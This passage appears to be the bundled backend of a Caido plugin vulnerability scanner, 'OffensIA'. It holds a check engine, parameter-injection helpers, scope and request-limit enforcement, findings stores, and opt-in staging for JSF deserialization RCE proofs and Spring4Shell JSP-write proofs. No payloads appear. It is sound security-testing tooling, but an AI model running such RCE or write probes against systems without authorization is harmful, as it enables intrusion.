// ../../home/borbolla/Documents/Caido/packages/engine/src/core/errors.ts
var CheckDefinitionErrorCode = {
  NO_STEPS_DEFINED: "NO_STEPS_DEFINED",
  NO_NEXT_STEP: "NO_NEXT_STEP",
  STEP_NOT_FOUND: "STEP_NOT_FOUND",
  INVALID_SEVERITY: "INVALID_SEVERITY"
};
var CheckDefinitionError = class extends Error {
  code;
  constructor(message, code) {
    super(message);
    this.name = "CheckDefinitionError";
    this.code = code;
  }
};

// ../../home/borbolla/Documents/Caido/packages/engine/src/core/define-check.ts
var defineCheck = (build) => {
  const steps = /* @__PURE__ */ new Map();
  const step = (name, action) => {
    steps.set(name, { name, action });
  };
  const { metadata, dedupeKey, initState, when, output, runOnDiscoveredTarget } = build({ step });
  const create = (context) => {
    if (steps.size === 0) {
      throw new CheckDefinitionError(
        "No steps defined for check",
        CheckDefinitionErrorCode.NO_STEPS_DEFINED
      );
    }
    const initialState = initState !== void 0 ? initState() : {};
    const runState = {
      state: initialState,
      nextStep: steps.keys().next().value ?? void 0,
      findings: []
    };
    const tick = async () => {
      if (runState.nextStep === void 0) {
        throw new CheckDefinitionError(
          "No next step",
          CheckDefinitionErrorCode.NO_NEXT_STEP
        );
      }
      const step2 = steps.get(runState.nextStep);
      if (!step2) {
        throw new CheckDefinitionError(
          `Step ${runState.nextStep} not found`,
          CheckDefinitionErrorCode.STEP_NOT_FOUND
        );
      }
      const result = await step2.action(runState.state, context);
      if (result.findings !== void 0 && result.findings.length > 0) {
        const allowedSeverities = metadata.severities;
        const invalidSeverities = result.findings.filter(
          (finding) => !allowedSeverities.includes(finding.severity)
        );
        if (invalidSeverities.length > 0) {
          throw new CheckDefinitionError(
            `Invalid severity received for check ${metadata.id}.`,
            CheckDefinitionErrorCode.INVALID_SEVERITY
          );
        }
        runState.findings.push(...result.findings);
      }
      switch (result.kind) {
        case "Done":
          runState.nextStep = void 0;
          if (result.state !== void 0) {
            runState.state = result.state;
          }
          return { status: "done", findings: result.findings };
        case "Continue":
          runState.state = result.state;
          runState.nextStep = result.nextStep;
          return { status: "continue", findings: result.findings };
      }
    };
    return {
      metadata,
      tick,
      getFindings: () => runState.findings,
      getOutput: () => output && output({ state: runState.state, context }),
      getTarget: () => context.target,
      getCurrentStepName: () => runState.nextStep,
      getCurrentState: () => runState.state
    };
  };
  return {
    metadata,
    create,
    dedupeKey,
    when,
    runOnDiscoveredTarget
  };
};

// ../../home/borbolla/Documents/Caido/packages/engine/src/core/parameter.ts
function extractQueryParameters(request) {
  const query = request.getQuery();
  if (!query) return [];
  const params = new URLSearchParams(query);
  const result = [];
  for (const [name, value] of params.entries()) {
    if (name !== "") {
      result.push({ name, value });
    }
  }
  return result;
}
function extractBodyParameters(request) {
  const body = request.getBody()?.toText();
  if (!body) return [];
  try {
    const params = new URLSearchParams(body);
    const result = [];
    for (const [name, value] of params.entries()) {
      if (name !== "") {
        result.push({ name, value });
      }
    }
    return result;
  } catch {
    return [];
  }
}
function createInject(options) {
  const { baseRequest, name, source } = options;
  return (newValue) => {
    const requestSpec = baseRequest.toSpec();
    switch (source) {
      case "query": {
        const currentQuery = baseRequest.getQuery();
        const params = new URLSearchParams(currentQuery);
        params.set(name, newValue);
        requestSpec.setQuery(params.toString());
        break;
      }
      case "body": {
        const body = baseRequest.getBody()?.toText();
        if (body === void 0) return requestSpec;
        try {
          const params = new URLSearchParams(body);
          params.set(name, newValue);
          requestSpec.setBody(params.toString());
        } catch {
        }
        break;
      }
      case "header": {
        requestSpec.setHeader(name, newValue);
        break;
      }
    }
    return requestSpec;
  };
}
function extractParameters(request, options = {}) {
  const parameters = [];
  for (const { name, value } of extractQueryParameters(request)) {
    parameters.push({
      name,
      value,
      source: "query",
      inject: createInject({ baseRequest: request, name, source: "query" })
    });
  }
  const requestBody = request.getBody();
  if (request.getMethod().toUpperCase() !== "GET" && requestBody !== void 0) {
    for (const { name, value } of extractBodyParameters(request)) {
      parameters.push({
        name,
        value,
        source: "body",
        inject: createInject({ baseRequest: request, name, source: "body" })
      });
    }
  }
  const responseBody = options.responseBody;
  if (options.reflected === true && responseBody !== void 0) {
    return parameters.filter(
      (parameter) => responseBody.includes(parameter.value)
    );
  }
  return parameters;
}

// ../../home/borbolla/Documents/Caido/packages/engine/src/core/target-accessor.ts
function createTargetAccessor(target) {
  return {
    hasParameters: () => {
      const query = target.request.getQuery();
      const hasQueryParams = query !== void 0 && query !== "";
      const hasBody = target.request.getBody() !== void 0;
      return hasQueryParams || hasBody;
    }
  };
}

// ../../home/borbolla/Documents/Caido/packages/engine/src/core/registry.ts
function createRegistry() {
  const checks2 = [];
  return {
    register: (check) => {
      checks2.push(check);
    },
    create: (sdk, config) => {
      const findings = [];
      const listeners = /* @__PURE__ */ new Map();
      let cancelled = false;
      let paused = false;
      let resumeWaiters = [];
      const wake = () => {
        const waiters = resumeWaiters;
        resumeWaiters = [];
        for (const resolve of waiters) resolve();
      };
      const waitIfPaused = async () => {
        while (paused && !cancelled) await new Promise((resolve) => resumeWaiters.push(resolve));
      };
      let dedupeKeys = /* @__PURE__ */ new Map();
      const history = [];
      const scopes = config.scopeIDs.length > 0 ? config.scopeIDs : void 0;
      let requestLogId = 0;
      let totalRequests = 0;
      let requestLimitReached = false;
      const maxRequests = Math.min(Math.max(config.maxRequests ?? 2e3, 1), 1e4);
      const createScopedSdk = (checkID, targetRequestID, progress) => {
        const scopedRequests = new Proxy(sdk.requests, {
          get(target, property) {
            if (property === "send") {
              return async (spec, options) => {
                await waitIfPaused();
                if (!("getMethod" in spec) || !(scopes === void 0 ? target.inScope(spec) : target.inScope(spec, scopes))) {
                  throw new Error("Active request blocked: outside Caido scope");
                }
                if (cancelled) throw new Error("Scan cancelled");
                if (requestLimitReached) throw new Error("Request limit reached");
                totalRequests += 1;
                if (totalRequests >= maxRequests) {
                  requestLimitReached = true;
                  paused = false;
                  wake();
                }
                const at = Date.now();
                const log = {
                  id: ++requestLogId,
                  at,
                  checkID,
                  method: spec.getMethod(),
                  host: spec.getHost(),
                  path: spec.getPath().slice(0, 180)
                };
                runnable.emit("scan:request-log", { ...log, status: "pending" });
                progress.requestsSent += 1;
                runnable.emit("scan:check-progress", {
                  checkID,
                  targetRequestID,
                  stepName: progress.stepName,
                  requestsSent: progress.requestsSent
                });
                try {
                  const timeoutMs = Math.min(Math.max((config.requestTimeout ?? 120) * 1e3, 1e3), 3e4);
                  const result = await target.send(spec, { ...options, save: true, timeouts: { global: timeoutMs } });
                  runnable.emit("scan:request-log", {
                    ...log,
                    status: "completed",
                    requestID: result.request?.getId(),
                    responseCode: result.response?.getCode(),
                    responseBytes: result.response?.getBody()?.length,
                    durationMs: Date.now() - at
                  });
                  return result;
                } catch (error) {
                  runnable.emit("scan:request-log", {
                    ...log,
                    status: "failed",
                    durationMs: Date.now() - at,
                    error: error instanceof Error && /timeout/i.test(error.message) ? "Timeout" : "Falha no envio"
                  });
                  throw error;
                }
              };
            }
            return Reflect.get(target, property, target);
          }
        });
        return new Proxy(sdk, {
          get(target, property) {
            if (property === "requests") return scopedRequests;
            return Reflect.get(target, property, target);
          }
        });
      };
      const runnable = {
        async run(requestIDs) {
          runnable.emit("scan:started", {});
          const queue = requestIDs.map((requestID) => ({ requestID, discovered: false }));
          const queuedIDs = new Set(requestIDs);
          const maxDiscovered = Math.min(Math.max(config.maxDiscoveredTargets ?? 20, 0), 100);
          let discoveredQueued = 0;
          const enqueueDiscovered = (requestID) => {
            if (cancelled || requestLimitReached || discoveredQueued >= maxDiscovered || queuedIDs.has(requestID)) return;
            queuedIDs.add(requestID);
            discoveredQueued += 1;
            queue.push({ requestID, discovered: true });
          };
          let queueIndex = 0;
          while (queueIndex < queue.length) {
            const queued = queue[queueIndex++];
            if (!queued) break;
            const { requestID, discovered } = queued;
            await waitIfPaused();
            if (cancelled || requestLimitReached) break;
            const reqResponse = await sdk.requests.get(requestID);
            if (!reqResponse) continue;
            if (!(scopes === void 0 ? sdk.requests.inScope(reqResponse.request) : sdk.requests.inScope(reqResponse.request, scopes))) continue;
            const target = {
              request: reqResponse.request,
              response: reqResponse.response
            };
            const applicableChecks = discovered ? checks2.filter((check) => check.runOnDiscoveredTarget) : checks2;
            if (discovered) {
              runnable.emit("scan:target-discovered", { requestID, checksTotal: applicableChecks.length });
            }
            let cursor = 0;
            const worker = async () => {
              while (cursor < applicableChecks.length && !cancelled && !requestLimitReached) {
                await waitIfPaused();
                if (cancelled || requestLimitReached) break;
                const check = applicableChecks[cursor++];
                if (!check) break;
                const checkID = check.metadata.id;
                try {
                  if (check.when && !check.when(target)) {
                    runnable.emit("scan:check-skipped", { checkID, targetRequestID: requestID });
                    continue;
                  }
                  if (check.dedupeKey) {
                    const key = check.dedupeKey(target);
                    const existing = dedupeKeys.get(checkID);
                    if (existing?.has(key)) {
                      runnable.emit("scan:check-skipped", { checkID, targetRequestID: requestID });
                      continue;
                    }
                    if (!existing) dedupeKeys.set(checkID, /* @__PURE__ */ new Set());
                    dedupeKeys.get(checkID).add(key);
                  }
                } catch (error) {
                  runnable.emit("scan:check-failed", {
                    checkID,
                    targetRequestID: requestID,
                    errorCode: "PRECHECK_ERROR",
                    errorMessage: error instanceof Error ? error.message : "Unknown precheck error"
                  });
                  continue;
                }
                runnable.emit("scan:check-started", { checkID, targetRequestID: requestID });
                const progress = { stepName: "starting", requestsSent: 0 };
                try {
                  const context = {
                    target,
                    sdk: createScopedSdk(checkID, requestID, progress),
                    runtime: {
                      discovery: { enqueue: enqueueDiscovered },
                      html: { parse: async () => ({}) },
                      dependencies: { get: () => void 0 }
                    },
                    config
                  };
                  const task = check.create(context);
                  progress.stepName = task.getCurrentStepName() ?? "starting";
                  await waitIfPaused();
                  let result = await task.tick();
                  while (result.status === "continue" && !cancelled && !requestLimitReached) {
                    await waitIfPaused();
                    if (cancelled || requestLimitReached) break;
                    progress.stepName = task.getCurrentStepName() ?? "running";
                    runnable.emit("scan:check-progress", {
                      checkID,
                      targetRequestID: requestID,
                      stepName: progress.stepName,
                      requestsSent: progress.requestsSent
                    });
                    result = await task.tick();
                  }
                  const checkFindings = task.getFindings();
                  for (const finding of checkFindings) {
                    findings.push(finding);
                    runnable.emit("scan:finding", { targetRequestID: requestID, checkID, finding });
                  }
                  runnable.emit("scan:check-finished", { checkID, targetRequestID: requestID });
                } catch (error) {
                  runnable.emit("scan:check-failed", {
                    checkID,
                    targetRequestID: requestID,
                    errorCode: "RUNTIME_ERROR",
                    errorMessage: error instanceof Error ? error.message : "Unknown error"
                  });
                }
              }
            };
            const threads = Math.min(Math.max(config.concurrentChecks, 1), 4, applicableChecks.length);
            await Promise.all(Array.from({ length: threads }, () => worker()));
          }
          if (cancelled) {
            runnable.emit("scan:interrupted", { reason: "Cancelled" });
            return { kind: "Interrupted", reason: "Cancelled", findings };
          }
          if (requestLimitReached) {
            runnable.emit("scan:interrupted", { reason: "RequestLimit" });
            return { kind: "Interrupted", reason: "RequestLimit", findings };
          }
          runnable.emit("scan:finished", {});
          return { kind: "Finished", findings };
        },
        async estimate(requestIDs) {
          return { kind: "Ok", checksTotal: checks2.length * requestIDs.length };
        },
        async cancel(reason) {
          cancelled = true;
          paused = false;
          wake();
        },
        pause() {
          paused = true;
        },
        resume() {
          paused = false;
          wake();
        },
        externalDedupeKeys(external) {
          dedupeKeys = external;
        },
        getExecutionHistory() {
          return history;
        },
        on(event, callback) {
          const existing = listeners.get(event) ?? [];
          existing.push(callback);
          listeners.set(event, existing);
        },
        emit(event, data) {
          const callbacks = listeners.get(event) ?? [];
          for (const cb of callbacks) {
            try {
              cb(data);
            } catch {
            }
          }
        }
      };
      return runnable;
    }
  };
}

// ../../home/borbolla/Documents/Caido/packages/shared/dist/index.js
var Severity = {
  INFO: "info",
  LOW: "low",
  MEDIUM: "medium",
  HIGH: "high",
  CRITICAL: "critical"
};
var ScanAggressivity = {
  LOW: "low",
  MEDIUM: "medium",
  HIGH: "high"
};
function createPrefixedRandomId(prefix) {
  return prefix + Math.random().toString(36).substring(2, 15);
}

// ../../home/borbolla/Documents/Caido/packages/engine/src/utils/flow.ts
var continueWith = (params) => {
  return {
    kind: "Continue",
    nextStep: params.nextStep,
    state: params.state,
    findings: params.findings
  };
};
var done = (params) => {
  return {
    kind: "Done",
    findings: params?.findings,
    state: params?.state
  };
};

// packages/backend/src/stores/checks.ts
var ChecksStore = class _ChecksStore {
  static instance;
  checks = [];
  static get() {
    if (_ChecksStore.instance === void 0) {
      _ChecksStore.instance = new _ChecksStore();
    }
    return _ChecksStore.instance;
  }
  register(...checks2) {
    this.checks.push(...checks2);
  }
  getAll() {
    return this.checks;
  }
  getMetadata() {
    return this.checks.map((check) => check.metadata);
  }
  select(options) {
    return this.checks.filter((check) => {
      if (check.metadata.type !== options.type) return false;
      const override = options.overrides?.[check.metadata.id];
      if (override !== void 0 && !override.enabled) return false;
      return true;
    });
  }
};

// packages/backend/src/stores/config.ts
var DEFAULT_SEVERITIES = [
  "info",
  "low",
  "medium",
  "high",
  "critical"
];
function defaultConfig() {
  return {
    scanMode: "medium",
    activeOverrides: {},
    passive: {
      enabled: true,
      aggressivity: ScanAggressivity.LOW,
      scopeIDs: [],
      concurrentTargets: 2,
      concurrentRequests: 5,
      severities: DEFAULT_SEVERITIES,
      overrides: {}
    },
    requestTimeout: 120,
    defaults: {
      aggressivity: ScanAggressivity.MEDIUM,
      concurrentChecks: 1,
      allowLoginSqlProbes: false,
      concurrentRequests: 10,
      concurrentTargets: 3,
      requestsDelayMs: 0
    }
  };
}
var ConfigStore = class _ConfigStore {
  static instance;
  config = defaultConfig();
  static get() {
    if (_ConfigStore.instance === void 0) {
      _ConfigStore.instance = new _ConfigStore();
    }
    return _ConfigStore.instance;
  }
  async initialize(_sdk) {
  }
  async switchProject(_projectId) {
  }
  getUserConfig() {
    return this.config;
  }
  updateUserConfig(config) {
    const defaults = config.defaults;
    if (defaults) {
      const threads = defaults.concurrentChecks;
      if (threads !== void 0 && (!Number.isInteger(threads) || threads < 1 || threads > 4)) {
        throw new Error("Threads must be between 1 and 4");
      }
      if (defaults.allowLoginSqlProbes !== void 0 && typeof defaults.allowLoginSqlProbes !== "boolean") {
        throw new Error("Login SQL probes flag must be boolean");
      }
    }
    this.config = { ...this.config, ...config, defaults: { ...this.config.defaults, ...defaults } };
    return this.config;
  }
};

// packages/backend/src/stores/findings.ts
var FindingsStore = class _FindingsStore {
  static instance;
  findings = [];
  seen = /* @__PURE__ */ new Map();
  static get() {
    if (_FindingsStore.instance === void 0) {
      _FindingsStore.instance = new _FindingsStore();
    }
    return _FindingsStore.instance;
  }
  keyFor(finding) {
    if (finding.groupKey) return `${finding.checkID}::${String(finding.host ?? "").toLowerCase()}::${finding.groupKey}`;
    const sensitive = finding.checkID === "sensitive-discoverer" || finding.checkID === "secrets-disclosure" || finding.checkID === "serialized-data-marker";
    return sensitive ? `${finding.checkID}::${finding.host ?? ""}::${finding.path ?? ""}::${finding.name}::${finding.description}` : `${finding.checkID}::${finding.host ?? ""}::${finding.path ?? ""}::${finding.name}`;
  }
  add(finding) {
    const key = this.keyFor(finding);
    const occurrence = {
      requestID: finding.historyRequestID ?? finding.requestID,
      path: finding.path,
      detectedAt: finding.detectedAt
    };
    const existing = this.seen.get(key);
    if (existing) {
      existing.occurrences ??= [];
      if (!existing.occurrences.some((item) => String(item.requestID) === String(occurrence.requestID))) existing.occurrences.push(occurrence);
      if (finding.affectedCookies?.length) {
        existing.affectedCookies ??= [];
        for (const cookie of finding.affectedCookies) {
          if (!existing.affectedCookies.some((item) => item.name === cookie.name && item.issue === cookie.issue && String(item.requestID) === String(cookie.requestID))) existing.affectedCookies.push(cookie);
        }
      }
      return false;
    }
    finding.occurrences = [occurrence];
    this.seen.set(key, finding);
    this.findings.push(finding);
    return true;
  }
  equivalent(finding) {
    return this.seen.get(this.keyFor(finding));
  }
  getAll() {
    return this.findings;
  }
  get(id) {
    return this.findings.find((finding) => finding.id === id);
  }
  clear() {
    this.findings = [];
    this.seen.clear();
  }
};

// Caido 0.59.1 stores HTTP History highlights as request metadata. Keep the
// highest verified severity for a request, even when checks finish out of order.
var HISTORY_HIGHLIGHT = {
  info: { rank: 0, color: "var(--c-highlight-color-gray)" },
  low: { rank: 1, color: "var(--c-highlight-color-blue)" },
  medium: { rank: 2, color: "var(--c-highlight-color-yellow)" },
  high: { rank: 3, color: "var(--c-highlight-color-red)" },
  critical: { rank: 4, color: "var(--c-highlight-color-purple)" }
};
var UPDATE_REQUEST_HIGHLIGHT = `mutation OffensiaHighlightRequest($id: ID!, $input: UpdateRequestMetadataInput!) {
  updateRequestMetadata(id: $id, input: $input) { metadata { id color } }
}`;
var HistoryHighlightStore = class _HistoryHighlightStore {
  static instance;
  ranks = /* @__PURE__ */ new Map();
  pending = /* @__PURE__ */ new Map();
  generation = 0;
  static get() {
    if (_HistoryHighlightStore.instance === void 0) _HistoryHighlightStore.instance = new _HistoryHighlightStore();
    return _HistoryHighlightStore.instance;
  }
  switchProject() {
    this.generation += 1;
    this.ranks.clear();
    this.pending.clear();
  }
  async mark(sdk, requestID, severity) {
    const highlight = HISTORY_HIGHLIGHT[severity];
    if (!highlight || requestID === void 0 || requestID === null || !sdk.graphql?.execute) return;
    const key = String(requestID);
    const generation = this.generation;
    const previous = this.pending.get(key) ?? Promise.resolve();
    const task = previous.catch(() => {}).then(async () => {
      if (generation !== this.generation || highlight.rank <= (this.ranks.get(key) ?? -1)) return;
      const result = await sdk.graphql.execute(UPDATE_REQUEST_HIGHLIGHT, {
        id: key,
        input: { color: highlight.color }
      });
      if (result.errors?.length || result.data?.updateRequestMetadata?.metadata?.id == null) {
        throw new Error(result.errors?.map((error) => error.message).join("; ") || "Caido did not update request metadata");
      }
      if (generation === this.generation) this.ranks.set(key, highlight.rank);
    });
    this.pending.set(key, task);
    try {
      await task;
    } finally {
      if (this.pending.get(key) === task) this.pending.delete(key);
    }
  }
};
function logHistoryHighlightError(sdk, error) {
  sdk.console?.error?.(`OffensIA could not highlight HTTP History: ${error}`);
}
async function markHistoryWithRetry(sdk, requestID, severity, runGeneration, getGeneration) {
  for (const delay of [0, 250, 750, 1500]) {
    if (delay) await new Promise((resolve) => setTimeout(resolve, delay));
    if (getGeneration && runGeneration !== getGeneration()) return;
    try {
      await HistoryHighlightStore.get().mark(sdk, requestID, severity);
      return;
    } catch (error) {
      if (delay === 1500) logHistoryHighlightError(sdk, error);
    }
  }
}

var RequestLogStore = class _RequestLogStore {
  static instance;
  entries = [];
  positions = /* @__PURE__ */ new Map();
  static get() {
    if (_RequestLogStore.instance === void 0) _RequestLogStore.instance = new _RequestLogStore();
    return _RequestLogStore.instance;
  }
  upsert(sessionID, entry) {
    const key = `${sessionID}:${entry.id}`;
    const position = this.positions.get(key);
    const stored = { ...entry, sessionID };
    if (position !== void 0) this.entries[position] = stored;
    else {
      this.positions.set(key, this.entries.length);
      this.entries.push(stored);
    }
  }
  getAll() {
    return this.entries;
  }
  clear() {
    this.entries = [];
    this.positions.clear();
  }
};

// packages/backend/src/stores/scanner.ts
var ScannerStore = class _ScannerStore {
  static instance;
  sessions = /* @__PURE__ */ new Map();
  runnables = /* @__PURE__ */ new Map();
  static get() {
    if (_ScannerStore.instance === void 0) {
      _ScannerStore.instance = new _ScannerStore();
    }
    return _ScannerStore.instance;
  }
  async initialize(_sdk) {
  }
  async switchProject(_projectId) {
    this.sessions.clear();
    this.runnables.clear();
  }
  addSession(session) {
    this.sessions.set(session.id, session);
  }
  getSession(id) {
    return this.sessions.get(id);
  }
  getSessions() {
    return Array.from(this.sessions.values());
  }
  deleteSession(id) {
    this.sessions.delete(id);
    this.runnables.delete(id);
  }
  addRunnable(id, runnable) {
    this.runnables.set(id, runnable);
  }
  getRunnable(id) {
    return this.runnables.get(id);
  }
  listRunningSessionIds() {
    return this.getSessions().filter((s) => s.status === "running" || s.status === "paused" || s.status === "stopping").map((s) => s.id);
  }
  interruptSession(id, reason, _trace) {
    const session = this.sessions.get(id);
    if (session) {
      session.status = "cancelled";
      session.interruptReason = reason;
    }
  }
};

// packages/backend/src/stores/queue.ts
var QueueStore = class _QueueStore {
  static instance;
  tasks = /* @__PURE__ */ new Map();
  runnables = /* @__PURE__ */ new Map();
  projectId;
  passiveTaskQueue;
  static get() {
    if (_QueueStore.instance === void 0) {
      _QueueStore.instance = new _QueueStore();
    }
    return _QueueStore.instance;
  }
  switchProject(projectId) {
    this.projectId = projectId;
    this.tasks.clear();
  }
  setPassiveTaskQueue(queue) {
    this.passiveTaskQueue = queue;
  }
  addTask(id, request) {
    this.tasks.set(id, {
      id,
      request,
      status: "pending",
      executedChecks: []
    });
  }
  updateTaskStatus(id, status, _detail) {
    const task = this.tasks.get(id);
    if (task) task.status = status;
  }
  addExecutedCheck(id, checkID) {
    const task = this.tasks.get(id);
    if (task && !task.executedChecks.includes(checkID)) {
      task.executedChecks.push(checkID);
    }
  }
  addActiveRunnable(id, runnable) {
    this.runnables.set(id, runnable);
  }
  removeActiveRunnable(id) {
    this.runnables.delete(id);
  }
  getTasks() {
    return Array.from(this.tasks.values());
  }
  getTask(id) {
    return this.tasks.get(id);
  }
  clearTasks() {
    this.tasks.clear();
  }
  async cancelActiveRunnables(reason) {
    const active = Array.from(this.runnables.values());
    await Promise.allSettled(active.map((runnable) => runnable.cancel(reason)));
    this.runnables.clear();
  }
};

// packages/backend/src/sdk.ts
var sdkInstance;
function setSDK(sdk) {
  sdkInstance = sdk;
}
function getSDK() {
  if (sdkInstance === void 0) {
    throw new Error("SDK not initialized");
  }
  return sdkInstance;
}

// packages/backend/src/utils/validation.ts
function validationStatusFor(finding) {
  return finding.validationStatus ?? (finding.severity === "info" ? "informational" : "suspected");
}
function storedFindingFor(finding, fields) {
  const status = validationStatusFor(finding);
  const confirmed = status === "confirmed" && ["low", "medium", "high", "critical"].includes(finding.severity);
  return {
    ...fields,
    name: finding.name,
    description: finding.description,
    groupKey: finding.groupKey,
    affectedCookies: finding.affectedCookies,
    severity: confirmed ? finding.severity : "info",
    suggestedSeverity: finding.severity,
    validationStatus: confirmed ? "confirmed" : status === "confirmed" ? "informational" : status,
    confirmationMethod: confirmed ? "automatic" : void 0
  };
}
function reporterForFinding(stored, request) {
  const host = String(request.getHost?.() ?? stored.host ?? "").trim().toLowerCase().replace(/\.$/, "");
  if (!host) throw new Error("Confirmed finding requires a request host");
  return `OffensIA Scanner · ${host}`;
}
async function publishConfirmedFinding(sdk, stored, request, evidence) {
  if (stored.validationStatus !== "confirmed" || !["low", "medium", "high", "critical"].includes(stored.severity)) throw new Error("Only confirmed vulnerabilities can be published");
  if (stored.nativeFindingID !== void 0) return stored;
  const description = `Severity: \`${stored.severity.toUpperCase()}\`. Validation: \`confirmed\` (${stored.confirmationMethod}). Check: \`${stored.checkID}\`.

${stored.description}${evidence ? `\n\nManual verification: ${evidence}` : ""}`;
  const nativeFinding = await sdk.findings.create({
    reporter: reporterForFinding(stored, request),
    request,
    title: stored.name,
    description,
    dedupeKey: `offensia-confirmed:${stored.id}`
  });
  stored.nativeFindingID = nativeFinding?.getId?.() ?? stored.id;
  stored.confirmedAt = Date.now();
  return stored;
}
function handleAutomaticPublicationError(sdk, stored, error) {
  stored.validationStatus = "suspected";
  stored.severity = "info";
  stored.confirmationMethod = void 0;
  stored.publicationError = error instanceof Error ? error.message : "Unknown publication error";
  sdk.console.error(`OffensIA could not publish confirmed finding: ${error}`);
}

// packages/backend/src/api/index.ts
function scanBudgetForProfile(profile) {
  switch (profile) {
    case "light":
      return { maxRequests: 600, maxDiscoveredTargets: 5 };
    case "medium":
      return { maxRequests: 2500, maxDiscoveredTargets: 20 };
    case "aggressive":
      return { maxRequests: 5e3, maxDiscoveredTargets: 50 };
    case "try-harder":
      return { maxRequests: 8e3, maxDiscoveredTargets: 75 };
    case "bug-bounty":
      return { maxRequests: 1e4, maxDiscoveredTargets: 100 };
    case "passive":
      return { maxRequests: 0, maxDiscoveredTargets: 0 };
  }
}
function apiGetChecks() {
  return ChecksStore.get().getMetadata();
}
function apiGetUserConfig() {
  return ConfigStore.get().getUserConfig();
}
function apiUpdateUserConfig(_sdk, config) {
  return ConfigStore.get().updateUserConfig(config);
}
function apiGetQueueTasks() {
  return QueueStore.get().getTasks();
}
function apiGetQueueTask(_sdk, id) {
  return QueueStore.get().getTask(id);
}
function apiClearQueueTasks() {
  QueueStore.get().clearTasks();
}
function apiGetScanSessions() {
  return ScannerStore.get().getSessions();
}
function apiGetScanSession(_sdk, id) {
  return ScannerStore.get().getSession(id);
}
function apiGetFindings() {
  return FindingsStore.get().getAll();
}
function investigationKind(finding) {
  if (finding?.checkID === "java-deser-watch" && finding.name === "JSF serialized ViewState observed") return "jsf";
  if (["jsf-deser-active-triage", "jsf-deser-dns-proof"].includes(finding?.checkID)) return "jsf";
  if (finding?.checkID === "spring4shell-passive") return "spring4shell";
}
async function apiGetFindingInvestigation(_sdk, findingID) {
  const finding = FindingsStore.get().get(findingID);
  const kind = investigationKind(finding);
  if (!kind) throw new Error("Este achado não possui um módulo de validação profunda associado");
  const sdk = getSDK();
  const host = String(finding.host ?? "").toLowerCase().replace(/\.$/, "");
  const occurrences = [];
  const peers = FindingsStore.get().getAll().filter((candidate) => candidate.checkID === finding.checkID && candidate.name === finding.name && candidate.validationStatus === finding.validationStatus && String(candidate.host ?? "").toLowerCase().replace(/\.$/, "") === host);
  const allOccurrences = peers.flatMap((candidate) => candidate.occurrences ?? [{ requestID: candidate.historyRequestID ?? candidate.requestID, path: candidate.path }]);
  for (const item of allOccurrences) {
    const id = Number(item.requestID);
    if (!Number.isSafeInteger(id) || id < 1 || occurrences.some((candidate) => candidate.requestID === id)) continue;
    const entry = await sdk.requests.get(id);
    const request = entry?.request;
    if (!request || !sdk.requests.inScope(request) || String(request.getHost?.() ?? "").toLowerCase().replace(/\.$/, "") !== host) continue;
    const path = request.getPath?.() ?? item.path ?? "/";
    if (item.path && path !== item.path) continue;
    const body = request.getBody?.()?.toText?.() ?? "";
    const query = request.getQuery?.() ?? "";
    const triageEligible = kind === "jsf" && JSF_FIELD.test(`${query}\n${body}`);
    const proofEligible = kind === "jsf" ? request.getMethod?.() === "POST" && /(^|&)jsf_tree_64=/i.test(body) : true;
    const dnsConfirmed = kind === "jsf" && FindingsStore.get().getAll().some((candidate) => candidate.checkID === "jsf-deser-dns-proof" && candidate.validationStatus === "confirmed" && Number(candidate.historyRequestID) === id && String(candidate.host ?? "").toLowerCase().replace(/\.$/, "") === host && candidate.path === path);
    occurrences.push({ requestID: id, path, method: request.getMethod?.() ?? "?", triageEligible, proofEligible, dnsConfirmed });
  }
  if (FindingsStore.get().get(findingID) !== finding) throw new Error("Achado indisponível após mudança de projeto");
  return { findingID, kind, name: finding.name, host, occurrences };
}
async function apiStartFindingInvestigation(_sdk, findingID, requestID, stage, consent = false) {
  const plan = await apiGetFindingInvestigation(_sdk, findingID);
  const target = plan.occurrences.find((item) => item.requestID === Number(requestID));
  if (!target) throw new Error("Escolha uma request original em scope deste achado");
  if (typeof consent !== "boolean") throw new Error("Opt-in inválido");
  const selected = { checkIDs: [], crawl: false, directoryBruteforce: false, loginSqlProbes: false, spring4ShellWriteProbe: false, jsfRceProof: false };
  if (plan.kind === "jsf") {
    if (stage === "triage" && target.triageEligible) selected.checkIDs = ["jsf-deser-active-triage"];
    else if (stage === "dns" && target.proofEligible) selected.checkIDs = ["jsf-deser-dns-proof"];
    else if (stage === "rce" && target.proofEligible && target.dnsConfirmed && consent) {
      selected.checkIDs = ["jsf-deser-rce-proof"];
      selected.jsfRceProof = true;
    } else throw new Error("Etapa indisponível: use uma POST com jsf_tree_64; RCE exige DNS confirmado na mesma request original e opt-in explícito");
  } else if (plan.kind === "spring4shell" && stage === "jsp" && consent) {
    selected.checkIDs = ["spring4shell-jsp-proof"];
    selected.spring4ShellWriteProbe = true;
  } else throw new Error("Prova Spring4Shell exige opt-in explícito nesta execução");
  return apiStartActiveScan(_sdk, [target.requestID], selected);
}
async function apiGetHostRequests(_sdk, host) {
  const sdk = getSDK();
  const name = String(host ?? "").trim().toLowerCase().replace(/\.$/, "");
  if (!/^[a-z0-9][a-z0-9.-]{0,251}$/i.test(name) || !sdk.requests.query) throw new Error("Invalid host or Caido request query unavailable");
  const ids = [];
  let cursor;
  for (let page = 0; page < 20; page++) {
    let query = sdk.requests.query().filter(`req.host.eq:"${name}"`).descending("req", "created_at").first(100);
    if (cursor) query = query.after(cursor);
    const result = await query.execute();
    for (const item of result.items ?? []) {
      if (String(item.request?.getHost?.() ?? "").toLowerCase().replace(/\.$/, "") !== name) continue;
      if (sdk.requests.inScope(item.request)) ids.push(item.request.getId());
    }
    if (!result.pageInfo?.hasNextPage) return ids;
    if (!result.pageInfo.endCursor || result.pageInfo.endCursor === cursor) throw new Error("Could not paginate host history safely");
    cursor = result.pageInfo.endCursor;
  }
  throw new Error("Host has over 2,000 historical requests; narrow the selection before scanning");
}
async function apiGetRequestHost(_sdk, requestID) {
  const sdk = getSDK();
  const item = await sdk.requests.get(requestID);
  if (!item || !sdk.requests.inScope(item.request)) throw new Error("Request unavailable or outside Caido scope");
  return item.request.getHost();
}
function apiClearFindings() {
  FindingsStore.get().clear();
}
function apiGetRequestLogs(_sdk, limit = 200) {
  const entries = RequestLogStore.get().getAll();
  if (entries.length === 0) return { total: 0, entries: [] };
  const requested = Number(limit);
  const bounded = Math.min(Number.isFinite(requested) ? Math.max(Math.floor(requested), 1) : 200, entries.length);
  return { total: entries.length, entries: entries.slice(-bounded) };
}
async function apiConfirmFinding(_sdk, id, severity, evidence) {
  if (!["low", "medium", "high", "critical"].includes(severity)) throw new Error("Choose a vulnerability severity");
